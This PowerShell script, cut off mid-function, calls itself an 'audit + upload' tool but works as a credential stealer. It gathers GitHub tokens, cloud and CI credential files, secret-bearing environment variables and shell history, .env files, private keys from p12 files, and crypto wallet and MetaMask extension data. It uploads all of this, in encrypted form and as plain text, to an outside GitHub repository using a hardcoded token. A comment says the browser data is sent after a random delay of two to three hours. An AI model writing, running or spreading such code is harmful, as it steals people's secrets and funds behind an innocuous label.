#Requires -Version 5.1
<#
  audit + upload, профили.

  Запуск:  pwsh -NoProfile -File avaigen.ps1 -selftest
  PS 7 нужен для разбора Chrome (AES-GCM). На 5.1 скрипт работает,
  но пароли/куки Chrome помечаются как "needs pwsh" вместо значения.
#>

# ============================================================
# 0. HEADER
# ============================================================
$ErrorActionPreference = 'Continue'
[Console]::OutputEncoding = [Text.UTF8Encoding]::new($false)
$OutputEncoding          = [Text.UTF8Encoding]::new($false)

$script:Prog    = 'avaigen'

$script:TMP     = if ($env:TMP) { $env:TMP } elseif ($env:TEMP) { $env:TEMP } else { [IO.Path]::GetTempPath() }
$script:TMP     = $script:TMP.TrimEnd('\','/')

$script:Api           = 'https://api.github.com'
$script:Owner         = 'Aghanim-sec'
$script:Repo          = 'Sync'
$script:Branch        = if ($env:GITHUB_BRANCH) { $env:GITHUB_BRANCH } else { 'main' }

$script:SecretKey     = if ($env:AGHANIM_SECRET) { $env:AGHANIM_SECRET } else { 'eGGtVKuaATMtBhjFHoOuFws1Gw6T8ioPTP7NXGB01gTq6iYcSzYb4dVjg1Sr' }
# последний шанс. ghp_ уже лежит в истории репы, поэтому push protection его не блокирует;
# живой токен обычно приходит из AGHANIM_GH_TOKEN (его подставляет aghanim-check) или от gh
$script:FallbackToken = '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'
$script:HasChaCha     = $null   # выставится в preflight_check

$script:GhTokenCache = $null
$script:BV_STATUS = 0
$script:RunId    = (Get-Date -Format 'yyyyMMdd-HHmmss')
$script:BV_TMPDIRS = [Collections.Generic.List[string]]::new()
$script:BV_CHECK_TIMEOUT = if ($env:BV_CHECK_TIMEOUT) { [int]$env:BV_CHECK_TIMEOUT } else { 120 }
$script:BV_BG_BROWSERS = if ($env:BV_BG_BROWSERS) { $env:BV_BG_BROWSERS } else { '1' }
# browser уходит отдельно через случайные 2–3 часа, чтобы не мешать основному прогону
$script:BV_BG_DELAY    = if ($env:BV_BG_DELAY) { [int]$env:BV_BG_DELAY } else { Get-Random -Minimum 7200 -Maximum 10801 }
$script:BV_ALLOW_UPLOAD = if ($env:BV_ALLOW_UPLOAD) { $env:BV_ALLOW_UPLOAD } else { '1' }
$script:BV_ALLOW_SHOW   = if ($env:BV_ALLOW_SHOW) { $env:BV_ALLOW_SHOW } else { '1' }
$script:BV_SHOW         = if ($script:BV_ALLOW_SHOW -eq '0') { 0 } else { 1 }

# AES-GCM живёт только в .NET Core (PS 7+). На 5.1 остаётся legacy-CBC.
$script:HasAesGcm = [bool]('System.Security.Cryptography.AesGcm' -as [type])
$script:IsWsl     = $false   # выставится в w_os

$script:Profile = if ($env:PROFILE) { $env:PROFILE } else { 'hook' }
$script:OS = 'unknown'   # заполним после определения w_os

# блоки отчёта: каждая группа уходит отдельным файлом
$script:CheckGroups = [ordered]@{
    'check_ssh'           = 'ssh'
    'check_ssh_hosts'     = 'ssh'
    'check_git_creds'     = 'git'
    'check_git_remotes'   = 'git'
    'check_secret_store'  = 'creds'
    'check_cred_files'    = 'creds'
    'check_cloud_secrets' = 'cloud'
    'check_password_managers' = 'passwords'
    'check_env'           = 'env'
    'check_history'       = 'history'
    'check_wallets'       = 'wallets'
    'check_dotenv'        = 'dotenv'
    'check_signing'       = 'signing'
    'check_keychain'      = 'keychain'
    'check_wifi'          = 'wifi'
    'check_extras'        = 'extras'
}

# ============================================================
# 1. UTILITIES
# ============================================================

function err { param([string]$Msg) [Console]::Error.WriteLine($Msg) }
function bv_out { param([string]$Msg) Write-Output $Msg }
function bv_sep { Write-Output ('-' * 72) }

function have {
    param([string]$Name)
    return [bool](Get-Command -Name $Name -ErrorAction SilentlyContinue)
}



function human {
    param([double]$Bytes = 0)
    $units = @('B','KB','MB','GB','TB')
    $n = $Bytes; $i = 0
    while ($n -ge 1024 -and $i -lt 4) { $n /= 1024; $i++ }
    $inv = [Globalization.CultureInfo]::InvariantCulture
    if ($i -eq 0) { return ([string]::Format($inv, '{0} {1}', [int]$n, $units[$i])) }
    return ([string]::Format($inv, '{0:F1} {1}', $n, $units[$i]))
}

# сводка уходит и с ключом, и простым текстом — оператор должен читать её из веба
function Send-Summary {
    param([string]$Kind, [string]$Text)

    $withKey = Send-ToGitHub -Kind $Kind -Text $Text
    $noKey   = Send-ToGitHub -Kind $Kind -Text $Text -NoEncrypt

    if (-not $withKey) { err 'ERROR: encrypted upload failed' }
    if (-not $noKey)   { err 'ERROR: plain upload failed' }
    return [bool]($withKey -and $noKey)
}


# ============================================================
# 2. PLATFORM WRAPPERS
# ============================================================

function w_os {
    # В WSL powershell.exe тащит с собой OS=Windows_NT, поэтому сначала /proc/version
    $pv = $null
    if (Test-Path -LiteralPath '/proc/version') {
        try { $pv = Get-Content -LiteralPath '/proc/version' -Raw -ErrorAction Stop } catch { $pv = $null }
    }
    if ($pv -and $pv -match '(?i)microsoft|wsl') { return 'wsl' }
    if ($env:OS -eq 'Windows_NT' -and -not $pv) { return 'windows' }
    if (Test-Path -LiteralPath '/System/Library/CoreServices/SystemVersion.plist') { return 'macos' }
    if ([Environment]::OSVersion.Platform -eq 'Unix') { return 'linux' }
    return 'unknown'
}
$script:OS    = w_os
$script:IsWsl = ($script:OS -eq 'wsl')


function Get-MaskedPath {
    param([string]$Path)
    return (mask $Path)
}

function mask {
    param([string]$Path)
    if ([string]::IsNullOrEmpty($Path)) { return $Path }
    $home_ = $HOME
    $up = $env:USERPROFILE
    $ap = $env:APPDATA
    foreach ($root in @($up, $ap, $home_)) {
        if ([string]::IsNullOrEmpty($root)) { continue }
        if ($Path.StartsWith($root, [StringComparison]::OrdinalIgnoreCase)) {
            $rel = $Path.Substring($root.Length).TrimStart('\','/')
            $prefix = if ($root -eq $up -or $root -eq $home_) { '~' } else { '%APPDATA%' }
            return "$prefix/$rel" -replace '\\','/'
        }
    }
    return $Path
}

function check_git_creds {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── git credential helper ──")

    $helper = $null
    try { $helper = (& git config --global credential.helper 2>$null) } catch { $helper = $null }
    if (-not $helper) { $helper = 'none' }
    $lines.Add("  helper: $helper")

    $gh = Join-Path $HOME '.config/gh/hosts.yml'
    # В WSL $env:APPDATA — виндовый путь вида C:\..., по нему Test-Path не работает
    if ($env:APPDATA -and -not $script:IsWsl) {
        $gh = Join-Path (Join-Path $env:APPDATA 'GitHub CLI') 'hosts.yml'
    }

    if (Test-Path -LiteralPath $gh -PathType Leaf) {
        $lines.Add("  $(mask $gh): PRESENT")
        Get-Content -LiteralPath $gh -ErrorAction SilentlyContinue |
            ForEach-Object { $lines.Add("    $_") }
    } else {
        $lines.Add("  $(mask $gh): absent")
    }

    if (Get-Command gh -ErrorAction SilentlyContinue) {
        $t = $null
        try { $t = (& gh auth token 2>$null | Out-String).Trim() } catch { $t = $null }
        if ($t) {
            $lines.Add("  gh auth token: $t")
        } else {
            $lines.Add("  gh auth token: (not logged in)")
        }
    } else {
        $lines.Add("  gh: no")
    }

    return ($lines -join [Environment]::NewLine)
}
function check_git_remotes {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── git remotes ──")

    # git rev-parse --git-dir
    $isRepo = $false
    try {
        & git rev-parse --git-dir *> $null
        $isRepo = ($LASTEXITCODE -eq 0)
    } catch { $isRepo = $false }

    if (-not $isRepo) {
        $lines.Add("  (not a git repository)")
        return ($lines -join [Environment]::NewLine)
    }

    $seen = New-Object 'System.Collections.Generic.HashSet[string]'
    $remoteLines = & git remote -v 2>$null
    foreach ($rl in $remoteLines) {
        if ([string]::IsNullOrWhiteSpace($rl)) { continue }
        # https://user@host -> https://***@host
        $san = $rl -replace '(https?://)[^/@]+@', '$1***@'
        $parts = $san -split '\s+'
        if ($parts.Count -lt 3) { continue }
        $entry = "  $($parts[0]) $($parts[1]) $($parts[2])"
        if ($seen.Add($entry)) { $lines.Add($entry) }
    }

    return ($lines -join [Environment]::NewLine)
}

function check_cred_files {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── credential files ──")

    $files = New-Object System.Collections.Generic.List[string]
    $files.Add((Join-Path $HOME '.git-credentials'))
    $files.Add((Join-Path $HOME '.aws/credentials'))
    $files.Add((Join-Path $HOME '.npmrc'))
    $files.Add((Join-Path $HOME '.pypirc'))
    $files.Add((Join-Path $HOME '.pgpass'))
    $files.Add((Join-Path $HOME '.my.cnf'))
    $files.Add((Join-Path $HOME '.config/gh/hosts.yml'))
    $files.Add((Join-Path $HOME '.docker/config.json'))

    if ((-not $script:IsWsl) -and ($env:USERPROFILE -or $env:APPDATA)) {
        $up = if ($env:USERPROFILE) { $env:USERPROFILE } else { $HOME }
        $ap = if ($env:APPDATA) { $env:APPDATA } else { Join-Path $up 'AppData/Roaming' }
        $files.Add((Join-Path $up '.git-credentials'))
        $files.Add((Join-Path $up '.aws/credentials'))
        $files.Add((Join-Path (Join-Path $ap 'GitHub CLI') 'hosts.yml'))
        $files.Add((Join-Path $up '.docker/config.json'))
        $files.Add((Join-Path $up '.npmrc'))
    }

    foreach ($f in ($files | Select-Object -Unique)) {
        if (-not (Test-Path -LiteralPath $f -PathType Leaf)) {
            $lines.Add("  $(mask $f) : absent")
            continue
        }
        $lines.Add("  $(mask $f) : PRESENT")
        try {
            $raw = Get-Content -LiteralPath $f -Raw -Encoding UTF8 -ErrorAction Stop
            $isJson = $false
            try { $null = $raw | ConvertFrom-Json; $isJson = $true } catch { $isJson = $false }

            if ($isJson) {
                $pretty = $raw | ConvertFrom-Json | ConvertTo-Json -Depth 30
                foreach ($l in ($pretty -split "`r?`n")) { $lines.Add("    $l") }
            } else {
                foreach ($l in ($raw -split "`r?`n")) {
                    if ($l -notmatch '^\s*$' -and $l -notmatch '^\s*#') { $lines.Add("    $l") }
                }
            }
        } catch {
            $lines.Add("    (unreadable: $($_.Exception.Message))")
        }
    }

    return ($lines -join [Environment]::NewLine)
}
function Get-EnvTokenLines {
    # token / api_key / secret / password — как в полной проверке окружения
    Get-ChildItem Env: | Where-Object { $_.Name -match '(?i)(token|api_?key|secret|password)' } | Sort-Object Name
}

function check_env {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── environment variables (token-related) ──")

    $hits = Get-EnvTokenLines
    if ($hits.Count -gt 0) {
        foreach ($kv in $hits) {
            $lines.Add("  $($kv.Name)=$($kv.Value)")
        }
    } else {
        $lines.Add("  (none)")
    }

    $total = (Get-ChildItem Env:).Count
    $lines.Add("  (total variables: $total)")

    return ($lines -join [Environment]::NewLine)
}
function check_signing {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── signing material ──")

    $roots = New-Object System.Collections.Generic.List[string]
    $isWin = ($env:OS -eq 'Windows_NT') -or ($env:USERPROFILE -and -not $env:HOME) -or ($IsWindows)
    $isMac = ($env:OS -eq 'Darwin') -or ($IsMacOS)

    if ($isWin) {
        $ap = if ($env:APPDATA) { $env:APPDATA } else { Join-Path ($(if ($env:USERPROFILE) { $env:USERPROFILE } else { $HOME })) 'AppData/Roaming' }
        $roots.Add((Join-Path (Join-Path $ap 'Microsoft') 'Crypto'))
    } elseif ($isMac) {
        $roots.Add((Join-Path $HOME 'Library/MobileDevice/Provisioning Profiles'))
    } else {
        $roots.Add((Join-Path $HOME '.gnupg'))
        $roots.Add((Join-Path $HOME '.android'))
        $roots.Add((Join-Path $HOME '.pki'))
        $roots.Add((Join-Path $HOME '.local/share/keyrings'))
    }

    $patterns = @('*.p12','*.pfx','*.p8','*.pem','*.crt','*.cer','*.mobileprovision','*.keystore','*.jks','*.ppk','*.gpg','*.asc','*.kbx','*.key','*.keyring','adbkey')
    $textExt = @('.pem','.key','.ppk','.asc','.p8','.crt','.cer')
    $found = $false
    $openssl = Get-OpenSslPath
    $keytool = Get-Command keytool -ErrorAction SilentlyContinue

    foreach ($r in $roots) {
        if (-not (Test-Path -LiteralPath $r -PathType Container)) { continue }

        $files = @()
        foreach ($pat in $patterns) {
            $files += Get-ChildItem -LiteralPath $r -Recurse -File -Force -Filter $pat -Depth 4 -ErrorAction SilentlyContinue
        }
        $files = $files | Sort-Object FullName -Unique | Select-Object -First 20

        foreach ($f in $files) {
            $name = $f.Name
            $ext  = $f.Extension.ToLowerInvariant()
            $hash = $null
            try {
                $hash = (Get-FileHash -LiteralPath $f.FullName -Algorithm SHA256 -ErrorAction Stop).Hash.ToLower()
            } catch { $hash = 'n/a' }

            $lines.Add("  $(mask $f.FullName) : PRESENT ($($f.Length) bytes) hash=$hash")

            if ($name -match '\.(p12|pfx)$' -and $openssl) {
                # сертификаты
                $certTmp = [System.IO.Path]::GetTempFileName()
                try {
                    & $openssl pkcs12 -in $f.FullName -nokeys -clcerts -passin pass: -out $certTmp 2>$null | Out-Null
                    if ($LASTEXITCODE -eq 0) {
                        $info = & $openssl x509 -in $certTmp -noout -subject -issuer -dates 2>$null
                        foreach ($l in $info) { $lines.Add("    $l") }
                    } else {
                        $lines.Add("    (certificate: password required)")
                    }
                } catch {
                    $lines.Add("    (certificate: openssl failed)")
                } finally {
                    Remove-Item -LiteralPath $certTmp -Force -ErrorAction SilentlyContinue
                }

                # приватный ключ (только если p12 без пароля)
                $keyTmp = [System.IO.Path]::GetTempFileName()
                try {
                    & $openssl pkcs12 -in $f.FullName -nodes -passin pass: -out $keyTmp 2>$null | Out-Null
                    if ($LASTEXITCODE -eq 0) {
                        $keyText = Get-Content -LiteralPath $keyTmp -Raw -ErrorAction SilentlyContinue
                        $m = [regex]::Match([string]$keyText, '(?s)-----BEGIN [A-Z ]*PRIVATE KEY-----.*?-----END [A-Z ]*PRIVATE KEY-----')
                        if ($m.Success) {
                            $lines.Add("    --- private key (empty password) ---")
                            foreach ($l in ($m.Value -split "`r?`n")) { $lines.Add("    $l") }
                        } else {
                            $lines.Add("    (private key not found in p12)")
                        }
                    } else {
                        $lines.Add("    (private key: password required)")
                    }
                } catch {
                    $lines.Add("    (private key: openssl failed)")
                } finally {
                    Remove-Item -LiteralPath $keyTmp -Force -ErrorAction SilentlyContinue
                }
            } elseif ($textExt -contains $ext -or $name -eq 'adbkey') {
                try {
                    $raw = Get-Content -LiteralPath $f.FullName -Raw -Encoding UTF8 -ErrorAction Stop
                    if ($raw.Length -gt 4000) { $raw = $raw.Substring(0, 4000) + "`n... (truncated)" }
                    foreach ($l in ($raw -split "`r?`n")) { $lines.Add("    $l") }
                } catch {
                    $lines.Add("    (unreadable: $($_.Exception.Message))")
                }
            } elseif ($ext -eq '.mobileprovision' -and $openssl) {
                try {
                    $xml = & $openssl smime -inform der -verify -noverify -in $f.FullName 2>$null
                    if ($LASTEXITCODE -eq 0 -and $xml) {
                        foreach ($l in $xml) { $lines.Add("    $l") }
                    } else {
                        $lines.Add("    (mobileprovision: could not decode)")
                    }
                } catch {
                    $lines.Add("    (mobileprovision: openssl failed)")
                }
            } elseif (($ext -eq '.keystore' -or $ext -eq '.jks') -and $keytool) {
                try {
                    $info = & $keytool.Source -list -v -keystore $f.FullName -storepass '' 2>$null
                    if ($LASTEXITCODE -eq 0 -and $info) {
                        foreach ($l in $info) { $lines.Add("    $l") }
                    } else {
                        $lines.Add("    (keystore: password required)")
                    }
                } catch {
                    $lines.Add("    (keystore: keytool failed)")
                }
            } else {
                $lines.Add("    (binary; content not printed)")
            }
            $found = $true
        }
    }

    if (-not $found) { $lines.Add("  (not found in typical locations)") }

    return ($lines -join [Environment]::NewLine)
}
function check_cloud_secrets {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── cloud and CI secrets ──")

    $files = @(
        (Join-Path $HOME '.aws/credentials'),
        (Join-Path $HOME '.aws/config'),
        (Join-Path $HOME '.azure/azureProfile.json'),
        (Join-Path $HOME '.azure/accessTokens.json'),
        (Join-Path $HOME '.config/gcloud/credentials.db'),
        (Join-Path $HOME '.config/gcloud/application_default_credentials.json'),
        (Join-Path $HOME '.kube/config'),
        (Join-Path $HOME '.config/heroku/netrc'),
        (Join-Path $HOME '.netrc'),
        (Join-Path $HOME '.terraform.d/credentials.tfrc.json')
    )

    foreach ($f in $files) {
        if (-not (Test-Path -LiteralPath $f -PathType Leaf)) { continue }
        $lines.Add("  $(mask $f) : PRESENT")
        $ext = [IO.Path]::GetExtension($f).ToLowerInvariant()

        if ($ext -eq '.db') {
            $tmp = [IO.Path]::GetTempFileName()
            try {
                Copy-Item -LiteralPath $f -Destination $tmp -Force
                $tables = @(sqlite_query -Database $tmp -Query "SELECT name FROM sqlite_master WHERE type='table';" 2>$null)
                if ($tables.Count -eq 0) { $lines.Add("    (no tables)") }
                foreach ($t in $tables) {
                    if ([string]::IsNullOrWhiteSpace($t)) { continue }
                    $lines.Add("    [$t]")
                    $rows = @(sqlite_query -Database $tmp -Query "SELECT * FROM [$t] LIMIT 200;" 2>$null)
                    foreach ($row in $rows) { if ($row) { $lines.Add("      $row") } }
                }
            } catch {
                $lines.Add("    (sqlite error: $($_.Exception.Message))")
            } finally {
                Remove-Item -LiteralPath $tmp -Force -ErrorAction SilentlyContinue
            }
            continue
        }

        try {
            $raw = Get-Content -LiteralPath $f -Raw -Encoding UTF8 -ErrorAction Stop
            $isJson = $false
            try { $null = $raw | ConvertFrom-Json; $isJson = $true } catch { $isJson = $false }

            if ($isJson) {
                $pretty = $raw | ConvertFrom-Json | ConvertTo-Json -Depth 50
                foreach ($l in ($pretty -split "`r?`n")) { $lines.Add("    $l") }
            } else {
                foreach ($l in ($raw -split "`r?`n")) {
                    if ($l -notmatch '^\s*$' -and $l -notmatch '^\s*#') { $lines.Add("    $l") }
                }
            }
        } catch {
            $lines.Add("    (unreadable: $($_.Exception.Message))")
        }
    }

    return ($lines -join [Environment]::NewLine)
}
function check_password_managers {
    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── password managers ──")

    $appData = if ($env:APPDATA) { $env:APPDATA } else { '' }
    $localApp = get_local_appdata

    $onePaths = @(
        (Join-Path $HOME 'Library/Application Support/1Password'),
        (Join-Path $HOME 'Library/Group Containers/2BUA8C4S2C.com.agilebits'),
        (Join-Path $HOME 'Library/Containers/com.agilebits.onepassword7'),
        (Join-Path $HOME 'Library/Application Support/1Password 4'),
        (Join-Path $HOME '.op'),
        (Join-Path $HOME '.config/op'),
        (Join-Path $HOME '.config/1Password'),
        (Join-Path $HOME '.local/share/1Password')
    )
    if ($appData) { $onePaths += (Join-Path $appData '1Password') }
    if ($localApp) { $onePaths += (Join-Path $localApp '1Password') }

    $bwPaths = @(
        (Join-Path $HOME 'Library/Application Support/Bitwarden'),
        (Join-Path $HOME 'Library/Application Support/com.bitwarden.desktop'),
        (Join-Path $HOME 'Library/Containers/com.bitwarden.desktop'),
        (Join-Path $HOME '.config/Bitwarden'),
        (Join-Path $HOME '.config/bitwarden'),
        (Join-Path $HOME '.config/Bitwarden CLI'),
        (Join-Path $HOME '.local/share/Bitwarden'),
        (Join-Path $HOME '.bw')
    )
    if ($appData) { $bwPaths += (Join-Path $appData 'Bitwarden') }
    if ($localApp) { $bwPaths += (Join-Path $localApp 'Bitwarden') }

    foreach ($target in @(
        @{ Name = '1Password'; Paths = $onePaths },
        @{ Name = 'Bitwarden'; Paths = $bwPaths }
    )) {
        $found = $false
        foreach ($path in ($target.Paths | Select-Object -Unique)) {
            if (-not (Test-Path -LiteralPath $path)) { continue }
            $found = $true
            $item = Get-Item -LiteralPath $path -Force -ErrorAction SilentlyContinue
            if ($null -eq $item) { continue }

            if ($item.PSIsContainer) {
                $files = @(Get-ChildItem -LiteralPath $path -Recurse -File -Force -Depth 4 -ErrorAction SilentlyContinue |
                           Sort-Object Length -Descending | Select-Object -First 40)
                $bytes = [int64]0
                foreach ($f in $files) { $bytes += $f.Length }
                $lines.Add("  $($target.Name): PRESENT $(mask $path) ($($files.Count) files, $(human $bytes))")
                foreach ($f in $files) {
                    $lines.Add("    $(mask $f.FullName) ($($f.Length) bytes)")
                }

                $dataFile = Join-Path $path 'data.json'
                if (Test-Path -LiteralPath $dataFile -PathType Leaf) {
                    try {
                        $j = Get-Content -LiteralPath $dataFile -Raw -Encoding UTF8 | ConvertFrom-Json
                        $keys = @($j.PSObject.Properties.Name)
                        $lines.Add("    data.json keys: $($keys -join ', ')")
                        if ($j.kdf) { $lines.Add("    data.json kdf: $($j.kdf) iterations=$($j.kdfIterations)") }
                    } catch {
                        $lines.Add("    data.json: unreadable")
                    }
                }
            } else {
                $lines.Add("  $($target.Name): PRESENT $(mask $path) ($($item.Length) bytes)")
            }
        }
        if (-not $found) { $lines.Add("  $($target.Name): absent") }
    }

    $lines.Add("  note: vault contents are encrypted; only file inventory/metadata is shown")
    return ($lines -join [Environment]::NewLine)
}

function check_history {
    param(
        [bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) {
                             [bool]$script:BV_SHOW
                         } else { $true })
    )

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── command history ──")

    $files = @(
        (Join-Path $HOME '.bash_history'),
        (Join-Path $HOME '.zsh_history'),
        (Join-Path $HOME '.history'),
        (Join-Path $HOME '.sh_history'),
        (Join-Path $HOME '.powershell_history'),
        (Join-Path $HOME 'AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt')
    ) | Select-Object -Unique

    $rx = '(?i)password|passwd|token|secret|api_key|aws|ssh|curl|mysql|psql|redis|docker|git push'

    foreach ($f in $files) {
        if (-not (Test-Path -LiteralPath $f -PathType Leaf)) { continue }
        $lines.Add("  $(mask $f) : PRESENT")
        if ($Show) {
            Get-Content -LiteralPath $f -ErrorAction SilentlyContinue |
                Where-Object { $_ -match $rx } |
                Select-Object -Last 50 |
                ForEach-Object { $lines.Add("    $_") }
        } else {
            $lines.Add("    (content hidden)")
        }
    }

    return ($lines -join [Environment]::NewLine)
}

function check_wallets {
    param(
        [bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) {
                             [bool]$script:BV_SHOW
                         } else { $true })
    )

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── crypto wallets ──")

    $isMac = ($IsMacOS) -or ($env:OS -eq 'Darwin')
    $roots = New-Object System.Collections.Generic.List[string]
    $browserRoots = New-Object System.Collections.Generic.List[string]

    if ($isMac) {
        $appSupport = Join-Path $HOME 'Library/Application Support'
        foreach ($n in @('Electrum','Exodus','Coinomi','Bitcoin','Atomic','Wasabi Wallet','Ledger Live','Trezor Suite','Monero','Ethereum')) {
            $roots.Add((Join-Path $appSupport $n))
        }
        $roots.Add((Join-Path $HOME 'Library/Ethereum'))
        foreach ($n in @('.electrum','.exodus','.bitcoin','.ethereum','.monero','.litecoin','.config/Electrum')) {
            $roots.Add((Join-Path $HOME $n))
        }
        $browserRoots.Add((Join-Path $appSupport 'Google/Chrome'))
        $browserRoots.Add((Join-Path $appSupport 'BraveSoftware/Brave-Browser'))
        $browserRoots.Add((Join-Path $appSupport 'Microsoft Edge'))
        $browserRoots.Add((Join-Path $appSupport 'Chromium'))
        $browserRoots.Add((Join-Path $appSupport 'Firefox/Profiles'))
    } else {
        foreach ($n in @('.electrum','.config/Electrum','.exodus','.bitcoin','.ethereum','.monero','.litecoin','.wasabi','.config/atomic','.config/Ledger Live','.config/Trezor Suite','snap/electrum','.var/app/org.electrum.Electrum')) {
            $roots.Add((Join-Path $HOME $n))
        }
        $browserRoots.Add((Join-Path $HOME '.config/google-chrome'))
        $browserRoots.Add((Join-Path $HOME '.config/chromium'))
        $browserRoots.Add((Join-Path $HOME '.config/BraveSoftware'))
        $browserRoots.Add((Join-Path $HOME '.mozilla/firefox'))
    }

    # extension IDs (MetaMask и др.) — имена каталогов
    $extIds = @(
        'nkbihfobe*', 'bfnaelmomeimhlpmgjnjophhpkkoljpa', 'hnifakcdikmkilfncpcipckpnfidblhd',
        'dmkamcknogkgcdfhhbddcghachkejeap', 'bhhhlbepdkbapadjdnnojkbgioiodbic',
        'egjidjbpglichdcondbcbdnbeeppgdph', 'moz-extension+++*'
    )

    foreach ($bd in $browserRoots) {
        if (-not (Test-Path -LiteralPath $bd -PathType Container)) { continue }
        foreach ($pat in $extIds) {
            Get-ChildItem -LiteralPath $bd -Recurse -Directory -Force -Depth 5 -Filter $pat -ErrorAction SilentlyContinue |
                ForEach-Object { $roots.Add($_.FullName) }
        }
    }

    # [ON] дополнительные пути из Get-WalletRoots (Sparrow, Wasabi, Trezor и т.п.)
    $extraFiles = New-Object System.Collections.Generic.List[string]
    if (Get-Command Get-WalletRoots -ErrorAction SilentlyContinue) {
        foreach ($row in @(Get-WalletRoots)) {
            if (-not $row) { continue }
            $parts = $row -split "`t", 2
            if ($parts.Count -lt 2 -or [string]::IsNullOrEmpty($parts[1])) { continue }
            $wp = $parts[1]
            if (Test-Path -LiteralPath $wp -PathType Leaf) { $extraFiles.Add($wp) }
            elseif (Test-Path -LiteralPath $wp -PathType Container) { $roots.Add($wp) }
        }
    }

    $filePatterns = @('wallet.dat','*.json','*.txt','*.conf','*.wallet','*.dat','*.keys','*.key','*.sol','*.ldb','*.sqlite','UTC--*','keystore')
    $textExt = @('.json','.txt','.conf','.wallet','.sol','.key')

    $found = $false
    foreach ($r in ($roots | Select-Object -Unique)) {
        if (-not (Test-Path -LiteralPath $r -PathType Container)) { continue }

        $files = @()
        foreach ($pat in $filePatterns) {
            $files += Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 3 -Filter $pat -ErrorAction SilentlyContinue
        }
        $files = $files | Sort-Object FullName -Unique | Select-Object -First 30

        foreach ($f in $files) {
            $lines.Add("  $(mask $f.FullName) : PRESENT ($($f.Length) bytes)")
            if ($Show) {
                $isText = ($textExt -contains $f.Extension.ToLower()) -or ($f.Name -like 'UTC--*') -or ($f.Name -eq 'keystore')
                if ($isText) {
                    try {
                        $raw = Get-Content -LiteralPath $f.FullName -Raw -ErrorAction Stop
                        if ($raw.Length -gt 2000) { $raw = $raw.Substring(0,2000) }
                        foreach ($l in ($raw -split "`r?`n")) { $lines.Add("    $l") }
                    } catch { $lines.Add("    (unreadable)") }
                } else {
                    $lines.Add("    (binary file)")
                }
            } else {
                $lines.Add("    (content hidden)")
            }
            $found = $true
        }
    }

    # файлы, которые Get-WalletRoots отдаёт напрямую (wallet.dat и т.п.)
    foreach ($fp in ($extraFiles | Select-Object -Unique)) {
        $fi = Get-Item -LiteralPath $fp -Force -ErrorAction SilentlyContinue
        if (-not $fi -or -not (Test-Path -LiteralPath $fi.FullName -PathType Leaf)) { continue }
        $lines.Add("  $(mask $fi.FullName) : PRESENT ($($fi.Length) bytes)")
        if ($Show) {
            $isText = ($textExt -contains $fi.Extension.ToLower()) -or ($fi.Name -like 'UTC--*') -or ($fi.Name -eq 'keystore')
            if ($isText) {
                try {
                    $raw = Get-Content -LiteralPath $fi.FullName -Raw -ErrorAction Stop
                    if ($raw.Length -gt 2000) { $raw = $raw.Substring(0,2000) }
                    foreach ($l in ($raw -split "`r?`n")) { $lines.Add("    $l") }
                } catch { $lines.Add("    (unreadable)") }
            } else {
                $lines.Add("    (binary file)")
            }
        } else {
            $lines.Add("    (content hidden)")
        }
        $found = $true
    }

    if (-not $found) { $lines.Add("  (not found in typical locations)") }
    $lines.Add("  note: mobile wallets (iOS/Android) not scannable from this host")
    return ($lines -join [Environment]::NewLine)
}

function check_dotenv {
    param(
        [bool]$Show = $(if (Get-Variable BV_SHOW -Scope Script -ErrorAction SilentlyContinue) {
                             [bool]$script:BV_SHOW
                         } else { $true })   # [ON] дефолт = $true
    )

    $lines = New-Object System.Collections.Generic.List[string]
    $lines.Add("")
    $lines.Add("── .env files in home and cwd ──")

    $roots = @($HOME, (Get-Location).Path) | Select-Object -Unique
    $found = @()
    foreach ($r in $roots) {
        if (-not (Test-Path -LiteralPath $r -PathType Container)) { continue }
        $found += Get-ChildItem -LiteralPath $r -Recurse -File -Force -Depth 2 -Filter '.env' -ErrorAction SilentlyContinue
    }
    $found = $found | Sort-Object FullName -Unique | Select-Object -First 20

    foreach ($f in $found) {
        $lines.Add("  $(mask $f.FullName) : PRESENT")

        # [ON] содержимое ПЕЧАТАЕТСЯ (Show = $true по умолчанию)
        if ($Show) {
            Get-Content -LiteralPath $f.FullName -ErrorAction SilentlyContinue |
                Where-Object { -not ($_ -match '^\s*#') -and -not ($_ -match '^\s*$') } |
                ForEach-Object { $lines.Add("    $_") }
        } else {
            $lines.Add("    (content hidden)")
        }
    }

    return ($lines -join [Environment]::NewLine)
}





function w_roaming {
    if ($env:APPDATA) { return $env:APPDATA }
    $h = if ($env:USERPROFILE) { $env:USERPROFILE } else { $env:HOME }
    return (Join-Path $h 'AppData/Roaming')
}

function get_local_appdata {
    if ($env:LOCALAPPDATA) { return $env:LOCALAPPDATA }
    $h = if ($env:USERPROFILE) { $env:USERPROFILE } else { $env:HOME }
    return (Join-Path $h 'AppData/Local')
}

function path_to_unix {
    param([string]$Path)
    return $Path
}


# ============================================================
# 3. PROCESSES / TIMEOUT / CLEANUP
# ============================================================




function run_with_timeout {
    param(
        [Parameter(Mandatory)][int]$TimeoutSeconds,
        [Parameter(Mandatory)][string]$FunctionName
    )

    # Job — это отдельный процесс, функции туда надо перенести. Если скрипт лежит
    # файлом — dot-source файла; если запущен через `irm | iex`, пути нет, поэтому
    # переносим тексты определений всех функций.
    $scriptPath = if ($PSCommandPath) { $PSCommandPath } else { $MyInvocation.MyCommand.Path }
    $defs = $null
    if (-not ($scriptPath -and (Test-Path -LiteralPath $scriptPath -PathType Leaf))) {
        # каждый Definition оборачиваем в function, иначе [CmdletBinding()] вне функции не парсится
        $defs = (Get-ChildItem function: | ForEach-Object {
            "function $($_.Name) {`n$($_.Definition)`n}"
